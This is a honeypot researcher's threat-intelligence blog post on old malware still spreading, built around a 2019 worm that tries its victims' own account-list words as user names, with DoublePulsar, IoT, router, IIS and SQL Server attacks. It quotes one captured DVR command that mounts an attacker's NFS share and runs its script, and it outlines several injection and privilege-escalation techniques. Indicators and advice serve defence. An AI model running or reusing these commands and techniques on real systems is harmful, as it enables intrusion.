---
title: "An old worm told me its victims' names"
subtitle: "It tries every word of their account list on the next computer, even the words that aren't names"
description: "A Windows worm from 2019 is still spreading. It tries its victims' own account names on the next computer, so its guesses say where it has been."
date: 2026-12-26 10:15:00 -0500
tags: [honeypot, threat-intel, botnet, research]
series: "five-fake-servers"
part: 7
---

My fake Windows file share gets a lot of password guessing. Most of it is
a list: Administrator, admin, user, test. One visitor from Brazil tried something else. Among its user names were eight first
names, two service accounts, and these: `Contas`, `de`, `para`.

That's Portuguese for "Accounts", "of" and "for". Nobody has an account called "for".

But I know a sentence with those words in it. On a Windows computer, the command `net user` lists the accounts on the machine, and
the first line says *User accounts for \\\\COMPUTER*. In Portuguese it starts with *Contas de usuário para*. The program had run that
command on a computer it had already taken, cut the answer at every space, and tried **every word** as a user name on the next
computer. Headline included.

Then I looked through the whole first week for the same mistake in other languages. Eleven addresses in eight countries make it, in English, Portuguese, Russian
and Chinese. A twelfth only tries three names. All twelve use the same passwords, and all twelve have the same last name on
their list, `k8h3d`. That name is known. It's the back door of a worm that
[Symantec](http://ar.norton.com/security_response/writeup.jsp?docid=2019-040311-4417-99&tabid=2) and
[Bitdefender](https://www.bitdefender.com/files/News/CaseStudies/study/280/Bitdefender-WhitePaper-Worm-Cryptominer-Beapy-PCASTLE.pdf)
described in 2019 as Beapy or PCASTLE. So it's one worm (proven), and seven years later it still goes from computer to computer.

The write-ups I found mention a fixed list of names and stolen Windows passwords. I found nothing public about names taken
from `net user`.

It means that the guesses say where the worm has been. I could read the first names of an office in Brazil. One visitor is the main
Windows server of a company in Vietnam. One seems to be a government office that hands out food rations in India. One is on the
network of a government's own IT department. I'm not naming any of them. They're the victims here, and they probably don't know.

*This comes from five fake servers I put on the internet in December 2026. Nothing an attacker sends ever runs on them, and they never
download anything. [Here is how they work](/blog/honeypot-failed-the-test/#how-they-work). Day one is December 19, and "the first week" ends at midday on
December 26. Unless it says otherwise, the numbers
are from the first 36 hours. Links and addresses are defanged
(`hxxp`, `[.]`).*

## The others that won't die

That worm isn't the only old thing out there. Malware doesn't retire. It keeps running on machines nobody looks after.

**DoublePulsar, nine years on.** `103.113.172[.]5` sent EternalBlue over SMB1 and asked whether the DoublePulsar
backdoor was installed. My honeypot said yes. It pushed a 103,936-byte payload, about 6 KB of shellcode followed by a
97,792-byte Windows program, and it sent the same payload twice. **MalwareBazaar had neither the payload nor the
program.** I've shared both; the program is listed there now, the payload isn't yet (checked on 12-23). There are far fewer unpatched SMB1 machines than in 2017, but someone is still
building payloads for them.

**Android TV boxes.** Four addresses pushed files over the Android debug port: a four-file mining kit, several of
whose parts have been in MalwareBazaar since 2020 (one is a CoinMiner), and a newer dropper (tagged `hagaseca`, first
seen in October 2026). One 334,752-byte part, starting with the bytes `nwlr`, is **unknown to MalwareBazaar** (checked on
12-23). I nearly lost these. A bug in my debug-port trap dropped its push records, and once stopped a server's process for five
seconds. I read the pushes back from the raw packet captures, hashing the files and keeping only the hashes.

**A Raspberry Pi worm, still spreading.** An infected Raspberry Pi on a home connection in Portugal signed in with
`pi / raspberryraspberry993311`, the password this worm sets on Pis it has taken over. Then it tried `pi / raspberry`
and copied in a 4,745-byte script (MalwareBazaar: an IRC bot, first seen in November 2025). SANS ISC described the
same worm earlier this year, in ["Four Seconds to Botnet"](https://isc.sans.edu/diary/32708). It is still going.

**DVRs that mount the attacker's disk.** The fake DVR port (34567) was attacked within seven minutes of going live.
There was no sign-in, just a debug-shell command:

```
cd /var;umount -f x;mkdir x;mount -o intr,nolock,tcp,exec 37.49.229[.]65:/srv/nfs/share x;sh x/dvr.sh
```

The device mounts the attacker's NFS share and runs the script straight from it, so it needs no `wget` and writes
nothing to flash. Four addresses on two hosting networks used two NFS servers. VulnCheck has written about the same
mount options against Hikvision cameras. NVD files a debug-shell command injection on that port as CVE-2026-61515,
for Puwell cameras.

**"spider": one router botnet, two exploits.** The same dropper arrived through two router flaws:

- a `set_wifi_client` injection into some router's `/cgi-bin/webapi`, from 9 addresses in 8 networks, probably
  earlier victims. The MAC address field is pasted into an awk program, so `BEGIN{system(...)}` runs a shell command.
  For four days I couldn't find that endpoint in any public source, or work out which router it belongs to. On day five it
  got a name: [CVE-2026-155818](https://www.cve.org/CVERecord?id=CVE-2026-155818), in two routers made by Zbtlink (the
  WG3526 and the Z8103AX). Jincheng Wang and Jérémy Scion of Sekoia found it, and Sekoia had seen attempts since late
  November, weeks before my servers existed. By then 27 addresses had tried it on mine. No fixed version was named when I
  looked, so if you have one, keep its web page off the internet.
- an ASUS pair: a script uploaded as a "certificate" with `SETROOTCERTIFICATE`, then run with `APPLYAPP`.

The dropper picks a build for the processor, saves it as `/dev/.sp` and starts it with `SPIDER_NAME=selfrep`, so the
program spreads itself. One of its two payload hosts sits inside the same /24 as [the network that checked whether I
was real](/blog/honeypot-failed-the-test/).

**NemesIIS.** Microsoft patched NemesIIS (CVE-2026-142748, classic ASP.NET on IIS, CVSS 9.8) on December 8, and
CISA lists it as exploited. On day one, a scanner calling itself `nemesiis-go` (`188.166.43[.]83`) sent 817 requests
to one server's web port, in two bursts. They cycled through 242 combinations: 11 paths (Outlook on the web, Citrix, RD
Web, ActiveSync, WSUS ...) times 22 .NET builds.

The check reaches a stock admin page that compiles as VB.NET. It uses an ASP.NET cookieless-session token and a very
long path, and smuggles code in with curly quotes and Unicode line separators. If the code runs, the reply says
`NEMESIIS-RCE:<machine name>`. Since the end of day one, one build "works" on my server.

On day two, a public proof-of-concept (its User-Agent says so) got that "vulnerable" answer, and just after these 36
hours the same address came back to use it. It asked the server to run `cmd` with a command carried in a request
header, then asked for a file from the temporary folder, presumably the command's output. It sent the `cmd` step 39
times in 50 minutes, across three builds, and also tried a simpler version that returns the output directly. My
honeypot didn't understand any of it. On the build that "works" it gave the same line it gives the check, which can't
have looked right, and the visitor left. I didn't record the header, so I don't know what it wanted to run. I first
read those visits as more checks, and they weren't.

## SQL Server: gangs clearing each other out

The GPU server runs a fake SQL Server that lets a weak `sa` password in. Two kits showed up.

**Kit one, "Potato"**: first from `93.91.197[.]34`, and from 14 addresses in all, mostly in China. One session of
44 batches:

- It drops `xp_cmdshell` and the OLE and registry procedures, then re-creates and turns on `xp_cmdshell`. It switches
  on CLR, marks `master` TRUSTWORTHY, turns off the default trace and stops every running trace.
- It deletes dozens of other gangs' jobs and logins by name (`kugou2010`, `shengda.exe`, `ftpback.exe`, `pdoor.exe`,
  `kisadminnew1` ...). It resets every other login's password, adds its own sysadmin login, makes
  `NT AUTHORITY\SYSTEM` a sysadmin, and schedules a batch file to run daily.
- It loads three .NET assemblies into the database and runs each one:
  - `testcopysql`: MalwareBazaar calls it TurtleLoader, a shellcode loader.
  - `SweetShellcodeclr35`: JuicyPotato.
  - `godClr`: GodPotato, by its name. MalwareBazaar also tags it Emotet/Heodo, which looks like a mislabel.

  The two Potatoes are privilege-escalation tools that turn a service account into SYSTEM. MalwareBazaar has had all
  three since June 2025.

**Kit two, `CLR_module` and `ClrExec`**: 19 addresses, 65 sessions, two seconds between steps. It turns on CLR, drops
strict security, loads `CLR_module`, creates `dbo.ClrExec @cmd` and runs PowerShell through it. The first command is
`Get-Service ks*`, which asks whether Kingsoft antivirus is installed. Then it downloads. The assembly came in two
builds:

- 6,656 bytes. MalwareBazaar didn't have it until I shared it; VirusTotal has had it since about 12-10, with 15 engines
  flagging it.
- 381,952 bytes, sent by 8 of the addresses. **MalwareBazaar had never seen it**; it has it now because I shared it. My
  honeypot first fingerprinted it as only its first 99,972 bytes, because it read just part of a long batch. That bug is fixed.

## What was inside the files

Since day five, a program of mine reads every kept file for the things an attacker can't do without: the servers it calls,
the pools it mines at, the wallet it pays, the keys it plants. It looks inside archives, packed programs and text that is
encoded to hide it. Nothing is ever started. The first 2,800 files gave me the inside of the miner in pieces
([told here](/blog/honeypot-graphics-card-hunters/)), and two more things worth showing.

**Three tools for one SQL Server gang.** Windows programs that were sent straight into the database by 77 addresses all call
the same server in the end. Taking that one server away would hurt more than blocking all 77.

**A cheap flood tool.** A script of 4 KB turns TV boxes with their debug port left open into a tiny attack network. It has
five commands: relay, flood a website, flood with small packets, report, and "agent", which fetches a list of new machines
to try from one server.

Six out of ten of the files are programs of [the botnet that hunts for AI keys](/blog/honeypot-botnet-hunts-ai-keys/). Those are full of addresses, and none of them is an
attacker's. They're the servers it was told to attack next. My program counts those lists and throws them away, because an
address on one belongs to a victim, and victims don't belong on a blocklist.

## What to do

- **On Windows, look for a local user called `k8h3d`.** If it's there, this worm has been. In your sign-in logs, failed sign-ins
  for users called `accounts` and `for` mean that another machine in your network has it.
- **Patch NemesIIS and React2Shell, and turn off SMB1.**
- **Change default passwords** on Raspberry Pis, DVRs, TV boxes and routers.

## Indicators

Addresses are defanged. An address can be a victim's machine, or have changed hands since, so treat a match as a reason to look,
not as proof. Anything an attacker made for one target is left out. The worm's own addresses
are left out: they belong to its victims.

| Indicator | What it is |
|---|---|
| `45.198.224[.]34` | "spider" payload host (Spamhaus DROP) |
| `103.113.172[.]5` | EternalBlue and DoublePulsar payload |
| `37.49.229[.]65`, `185.81.115[.]158` | NFS shares for the DVR loader |
| `188.166.43[.]83` | NemesIIS scanner |
| `103.177.240[.]198` | NemesIIS proof-of-concept that went on to try commands |
| `93.91.197[.]34` | SQL Server "Potato" kit |
| `103.79.78[.]162`, `107.148.13[.]151` | servers the SQL Server programs call |
| `143.203.219[.]172` | server of the TV box flood tool |
| `/dev/.sp` with `SPIDER_NAME=selfrep` | the "spider" router dropper |
| `nemesiis-go` | the NemesIIS scanner's User-Agent |
| Windows user `k8h3d` | the back door of the Beapy / PCASTLE worm |

| File | Size (bytes) | MalwareBazaar, 2026-12-23 | SHA-256 |
|---|---:|---|---|
| DoublePulsar payload | 103,936 | unknown (shared by me, not listed yet) | `e6e37f44467ffbe80be334e15a2cd74de88b3bdbc01b0663a0714cd88a8a0ab8` |
| its Windows program | 97,792 | unknown until I shared it | `1f9ff7ebb8ebc522fe8ab9b3e575b49c04d41cc60de0fe4120ab6dbd05074bc5` |
| `CLR_module` (large) | 381,952 | unknown until I shared it | `0f0d837c23b40b59675b082a1959e9aefd9603ba7437d661ffdd3254631ce042` |
| `CLR_module` (small) | 6,656 | unknown until I shared it (VirusTotal: 15 engines) | `16f7d391bb791272764088f822ba3275313b8dfaba56780155422dd9685ddf2f` |
| TV-box kit part (`nwlr`) | 334,752 | unknown | `d4e8c642ac8485d2ac316f16b5ed2285c93734c62a3e1bc2852a49f3737053c5` |
| `testcopysql` | 46,592 | TurtleLoader | `899cf1ff3b62b7ab14bc6731cc8251b8859168eaf73e95ab961298d401de1ecd` |
| `SweetShellcodeclr35` | 94,208 | JuicyPotato | `65436123e0c1d0fbed294a5c5a105a205fcb58335234d491160919271ce936e4` |
| `godClr` | 81,408 | GodPotato (also tagged Heodo) | `089b1081440a30970c863894845ae91e0dcbd8d91d73ac98c731ff3f1606caf6` |
| Raspberry Pi worm script | 4,745 | IRC bot | `6d1fe6ab3cd04ca5d1ab790339ee2b6577553bc042af3b7587ece0c195267c9b` |
| TV-box dropper | 41,681 | `hagaseca` | `30f4e1bc0cd96d4210765b18533eb0c5343f155a36b1a567132538242487d09c` |
| TV-box miner | 153,208 | CoinMiner | `d7188b8c575367e10ea8b36ec7cca067ef6ce6d26ffa8c74b3faa0b14ebb8ff0` |

{% assign parts = site.posts | where: "series", page.series | sort: "part" %}{% if parts.size > 1 %}
## More from the fake servers

{% for p in parts %}- {% if p.url == page.url %}{{ p.title }} (this one){% else %}[{{ p.title }}]({{ p.url | relative_url }}){% endif %}
{% endfor %}{% endif %}
